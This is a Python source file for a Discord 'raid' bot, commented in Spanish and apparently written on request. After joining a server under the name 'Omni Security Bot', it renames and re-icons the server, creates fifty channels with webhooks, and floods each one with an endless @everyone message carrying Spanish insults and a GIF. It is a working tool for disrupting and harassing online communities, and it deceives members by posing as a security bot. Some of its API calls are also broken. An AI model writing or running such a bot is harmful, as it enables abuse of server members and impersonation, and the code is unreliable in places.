import discord
from discord.ext import commands
import asyncio
import os
import sys
import aiohttp

# CONFIGURACIÓN DE IMÁGENES Y URLS
BOT_AVATAR_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png"
SPAM_GIF_URL = "https://cdn.discordapp.com/attachments/1578904249054797874/1578936989888024636/20261205_204025.gif"

# El mensaje exacto que pediste
RAID_MESSAGE = f"""@everyone
# Raid By Omni
# Omni On Top
# NOS LA PELAN 
# POR DEFENDER A LOS CHOTAS Y CONVERTIRSE EN UNO PUTA
{SPAM_GIF_URL}"""

class RaidBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.messages = True
        intents.guilds = True
        intents.members = True
        
        super().__init__(command_prefix='!', intents=intents)
        
        self.is_raiding = False
        self.active_webhooks = []
        self.tasks = []
        self.channel_count = 50  

    async def on_ready(self):
        print(f'Conectado como: {self.user}')
        try:
            # CORRECCIÓN: Cambiar el nombre del bot usando el atributo .name directamente
            # O usando edit() sin argumentos de nombre si no es soportado en esta versión
            await self.user.edit(name="Omni Security Bot", avatar_url=BOT_AVATAR_URL)
        except Exception as e:
            print(f"Error cambiando nombre del bot: {e}")

    @commands.command()
    async def raid(self, ctx):
        guild = ctx.guild
        if self.is_raiding:
            await ctx.send("⚠️ Ya hay un raid activo.")
            return

        self.is_raiding = True
        await ctx.send("🚀 **INICIANDO PROTOCOLO DE RAIDEO MASIVO...**")
        
        # Cambiar identidad del servidor
        try:
            await guild.icon.edit(url=BOT_AVATAR_URL)
            await guild.edit(name=f"[RAID] {guild.name}")
        except Exception as e:
            print(f"Error cambiando icono/nombre del servidor: {e}")

        channels_created = []
        
        for i in range(1, self.channel_count + 1):
            try:
                channel = await guild.create_text_channel(name=f"RAID_{i:02d}", topic="Mantente atento")
                channels_created.append(channel)
                
                webhook = await channel.create_webhook(
                    name="Omni Security Bot", 
                    avatar_url=BOT_AVATAR_URL
                )
                
                self.active_webhooks.append((webhook, channel))
                
                # Iniciar tarea de spam para este webhook específico
                task = asyncio.create_task(spam_loop(webhook))
                self.tasks.append(task)
                
                await asyncio.sleep(0.1)
                
            except Exception as e:
                print(f"Error creando canal {i}: {e}")

        await ctx.send(f"✅ **RAID ACTIVO: {len(channels_created)} CANALES SPAMMEANDO.**")
        await ctx.send("Usa `!stop` o banea el bot para terminar.")

    @commands.command()
    async def stop(self, ctx):
        if not self.is_raiding:
            await ctx.send("No hay raid activo.")
            return
            
        self.is_raiding = False
        
        for task in self.tasks:
            task.cancel()
            
        for webhook, channel in self.active_webhooks:
            try:
                await webhook.delete()
                await channel.delete()
            except:
                pass
                
        self.active_webhooks.clear()
        self.tasks.clear()
        
        await ctx.send("🛑 **RAID DETENIDO. Limpieza completada.**")

    async def on_disconnect(self):
        if self.is_raiding:
            print("Bot desconectado/baneado. Deteniendo raid...")
            self.is_raiding = False
            for task in self.tasks:
                task.cancel()
            for webhook, channel in self.active_webhooks:
                try:
                    await webhook.delete()
                    await channel.delete()
                except:
                    pass

async def spam_loop(webhook):
    """Bucle infinito que envía mensajes hasta que se cancele"""
    while True:
        try:
            await webhook.send(content=RAID_MESSAGE, username="Omni Security Bot", avatar_url=BOT_AVATAR_URL)
            await asyncio.sleep(0.2) 
        except discord.NotFound:
            break
        except discord.Forbidden:
            break
        except discord.HTTPException:
            await asyncio.sleep(1.0)
        except asyncio.CancelledError:
            break
        except Exception as e:
            print(f"Error genérico en spam: {e}")
            await asyncio.sleep(0.5)

def main():
    token = os.getenv('BOT_TOKEN')
    
    if not token:
        print("❌ Error: No se encontró la variable de entorno BOT_TOKEN.")
        print("   Ejemplo: export BOT_TOKEN='tu_token_aqui'")
        sys.exit(1)
        
    bot = RaidBot()
    try:
        bot.run(token)
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(f"Error crítico: {e}")

if __name__ == "__main__":
    main()